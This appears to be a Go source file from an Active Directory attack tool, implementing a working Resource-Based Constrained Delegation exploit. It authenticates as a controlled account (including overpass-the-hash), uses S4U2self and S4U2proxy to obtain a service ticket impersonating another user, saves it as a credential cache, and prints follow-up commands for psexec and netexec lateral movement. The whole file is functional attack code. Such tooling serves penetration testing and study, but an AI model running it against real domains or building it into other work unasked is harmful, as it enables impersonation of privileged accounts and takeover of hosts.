package kerberos

import (
	"fmt"
	"os"
	"strings"

	"github.com/jcmturner/gokrb5/v8/client"
	"github.com/jcmturner/gokrb5/v8/config"
	"github.com/jcmturner/gokrb5/v8/credentials"
	"github.com/jcmturner/gokrb5/v8/iana/nametype"
	"github.com/jcmturner/gokrb5/v8/types"
	"github.com/stingrai-io/stingad/internal/auth"
	"github.com/stingrai-io/stingad/internal/output"
)

// S4UExploit performs S4U2self + S4U2proxy as the controlled account to obtain a
// service ticket for `spn` while impersonating `impersonate` (the Kerberos half
// of a Resource-Based Constrained Delegation attack), then writes it to a krb5
// credential cache usable with `-k` tooling (impacket, NetExec, certipy).
//
// controlledPassword OR controlledHash authenticates the controlled account;
// pass "" for the one not used (hash enables overpass-the-hash).
func S4UExploit(controlled, controlledPassword, controlledHash, impersonate, spn, outFile string) error {
	output.PrintHeader("RBCD S4U Exploitation")

	ctx := auth.GetContext()
	if ctx == nil {
		return fmt.Errorf("authentication context not initialized")
	}
	realm := strings.ToUpper(ctx.Domain)

	output.PrintInfo("Controlled account: %s", controlled)
	output.PrintInfo("Impersonating:      %s", impersonate)
	output.PrintInfo("Target SPN:         %s", spn)

	krb5conf := config.New()
	krb5conf.LibDefaults.DefaultRealm = realm
	krb5conf.LibDefaults.Forwardable = true
	krb5conf.Realms = []config.Realm{{
		Realm: realm,
		KDC:   []string{ctx.DomainController + ":88"},
	}}

	// NewKrbClient handles overpass-the-hash and DC clock-skew compensation.
	cl, err := NewKrbClient(controlled, realm, controlledPassword, controlledHash, krb5conf, client.DisablePAFXFAST(true))
	if err != nil {
		return fmt.Errorf("create kerberos client: %w", err)
	}
	if err := cl.Login(); err != nil {
		return fmt.Errorf("failed to get TGT for %s: %w", controlled, err)
	}
	output.PrintSuccess("Got TGT for %s", controlled)

	rep, err := cl.GetServiceTicketS4U(impersonate, spn)
	if err != nil {
		if strings.Contains(err.Error(), "KDC_ERR_BADOPTION") {
			output.PrintWarning("KDC_ERR_BADOPTION at S4U2proxy — common causes:")
			output.PrintWarning("  • %s lacks the SPN's delegation rights, or", controlled)
			output.PrintWarning("  • the S4U2self ticket is not forwardable. On patched DCs")
			output.PrintWarning("    (CVE-2020-17049) RBCD needs the controlled account to have")
			output.PrintWarning("    TRUSTED_TO_AUTH_FOR_DELEGATION, or %s to be non-protected.", impersonate)
		}
		return fmt.Errorf("S4U exchange failed: %w", err)
	}
	output.PrintSuccess("Got S4U2proxy service ticket for %s as %s", spn, impersonate)

	// Assemble a ccache: client = impersonated user, server = target SPN.
	tktBytes, err := rep.Ticket.Marshal()
	if err != nil {
		return fmt.Errorf("marshal service ticket: %w", err)
	}
	clientName := types.NewPrincipalName(nametype.KRB_NT_PRINCIPAL, impersonate)
	cred := credentials.NewCCacheCredential(realm, clientName, realm, rep.Ticket.SName, rep.DecryptedEncPart.Key, tktBytes)
	cred.AuthTime = rep.DecryptedEncPart.AuthTime
	cred.StartTime = rep.DecryptedEncPart.StartTime
	cred.EndTime = rep.DecryptedEncPart.EndTime
	cred.RenewTill = rep.DecryptedEncPart.RenewTill
	cred.TicketFlags = rep.DecryptedEncPart.Flags

	blob, err := credentials.NewCCache(realm, clientName, cred).Marshal()
	if err != nil {
		return fmt.Errorf("marshal ccache: %w", err)
	}

	if outFile == "" {
		outFile = fmt.Sprintf("%s.ccache", strings.ToLower(impersonate))
	}
	if err := os.WriteFile(outFile, blob, 0o600); err != nil {
		return fmt.Errorf("write ccache: %w", err)
	}
	output.PrintSuccess("Saved ticket to %s (valid until %s)", outFile,
		rep.DecryptedEncPart.EndTime.Format("2006-01-02 15:04:05"))

	output.PrintHeader("Next Steps")
	fmt.Printf("  export KRB5CCNAME=%s\n", outFile)
	target := spn
	if i := strings.Index(spn, "/"); i >= 0 {
		target = spn[i+1:]
	}
	fmt.Printf("  netexec smb %s -k --use-kcache\n", target)
	fmt.Printf("  impacket-psexec -k -no-pass %s@%s\n", impersonate, target)
	fmt.Printf("  certipy ... -k -no-pass   # any Kerberos-aware tool\n")

	return nil
}
